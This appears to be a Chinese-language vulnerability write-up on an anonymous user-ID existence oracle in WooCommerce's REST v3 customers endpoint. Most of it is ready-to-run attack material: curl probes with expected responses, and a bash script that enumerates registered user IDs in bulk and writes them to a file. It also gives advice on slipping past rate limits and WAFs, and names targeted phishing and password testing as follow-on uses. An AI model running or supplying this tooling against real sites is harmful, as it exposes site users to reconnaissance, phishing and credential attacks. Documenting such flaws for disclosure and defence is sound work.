# WooCommerce REST v3 customers 用户 ID 存在性 oracle（匿名）

## 原理
`/wp-json/wc/v3/customers/{id}` 的控制器在 `permission_callback` 判定之前先做 `get_user_by('id')` 合法性校验：

- 用户 ID 不存在 → `404 {"code":"wc_user_invalid_id","message":"Invalid user ID."}`
- 用户 ID 存在但匿名无权 → `401 {"code":"woocommerce_rest_cannot_view","message":"Sorry, you cannot view this resource."}`

两种情况错误码不同，形成真假分叉，匿名即可顺序枚举站点注册用户 ID 的存在性。
`/customers/{id}/downloads` 走同一个 ID 校验，返回形态完全一致。

## 前置条件
- 目标 WordPress + WooCommerce，`/wp-json/` 可匿名访问（未禁用 REST、未被安全插件整段拦截）
- 0 Cookie、0 Authorization、0 consumer_key
- 一个已知存在的用户 ID 做阳性基线（自助注册返回的 id / 订单或评论的作者 id / `wp/v2/users` 拿到的 id）

## 请求与判据

### 1) 命名空间可达性
```bash
curl -s -o /dev/null -w '%{http_code}\n' -A "$UA" "https://TARGET/wp-json/wc/v3"
# 200 = 已挂载；404 rest_no_route = 未启用/被拦，后续不必打
```

### 2) 阴性基线（不存在的 ID）
```bash
curl -s -A "$UA" "https://TARGET/wp-json/wc/v3/customers/99999999"
# HTTP/2 404
# {"code":"wc_user_invalid_id","message":"Invalid user ID.","data":{"status":404}}
```

### 3) 阳性基线（存在的 ID）
```bash
curl -s -A "$UA" "https://TARGET/wp-json/wc/v3/customers/2249413"
# HTTP/2 401
# {"code":"woocommerce_rest_cannot_view","message":"Sorry, you cannot view this resource.","data":{"status":401}}
```

### 4) 同型端点二次确认
```bash
curl -s -A "$UA" "https://TARGET/wp-json/wc/v3/customers/99999999/downloads"   # 404 wc_user_invalid_id
curl -s -A "$UA" "https://TARGET/wp-json/wc/v3/customers/2249413/downloads"     # 401 woocommerce_rest_cannot_view
```

### 5) 批量枚举脚本
```bash
#!/usr/bin/env bash
TARGET="${1:-https://TARGET}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
START="${2:-1}"; END="${3:-2000}"; DELAY="${4:-4}"
for i in $(seq "$START" "$END"); do
  r=$(curl -s -A "$UA" -w '\n%{http_code}' "$TARGET/wp-json/wc/v3/customers/$i")
  code=$(printf '%s' "$r" | tail -n1)
  body=$(printf '%s' "$r" | sed '$d')
  case "$code" in
    401) echo "EXISTS  $i" ;;
    404) : ;;
    429|403|503) echo "BLOCKED at $i ($code)"; break ;;
    *)   echo "UNKNOWN $i -> $code ${body:0:120}" ;;
  esac
  sleep "$DELAY"
done | tee wc_user_ids.txt
```

## 失败/误判的常见原因
| 现象 | 原因 |
|---|---|
| 全 404，body 为 `rest_no_route` 或 HTML 404 | 命名空间未挂载 / 安全插件禁用 REST / 伪静态不匹配（改用 `?rest_route=/wc/v3/customers/{id}`） |
| 对 99999999 也返回 401 | ID 校验被插件或自定义代码跳过，无分叉，只能证明需鉴权 |
| 返回 200 + 用户对象 | WC key 校验被绕过 → 升级为未授权读取，按严重漏洞另立条目 |
| 429 / 403 / CF challenge | 限速或 WAF，不是"用户不存在"；降频、换 UA、先过 challenge |
| 401 但 code 是 `woocommerce_rest_cannot_view_orders` 等其它动作 | 打错端点，确认路径是 `/customers/{id}` |

## 影响面与后续利用
- 只泄露"该 ID 存在"，不返回 email/姓名/地址/订单，故定为 low。
- 产出的是**有效账号 ID 列表**：可用于关联 `wp/v2/users/{id}` 的 slug、文章作者、订单/回调日志中的 customer_id；
- 为用户枚举（配合 `?author=N`、`wp-json/wp/v2/users`）、定向钓鱼、以及针对自定义登录接口的口令强度验证提供真实用户名/ID 输入。
- 与同站 `/wp-json/wc/store/v1/order/{id}` 的订单号 oracle 是同族思路（ID 校验先于鉴权），可并列作为批量枚举的基础设施。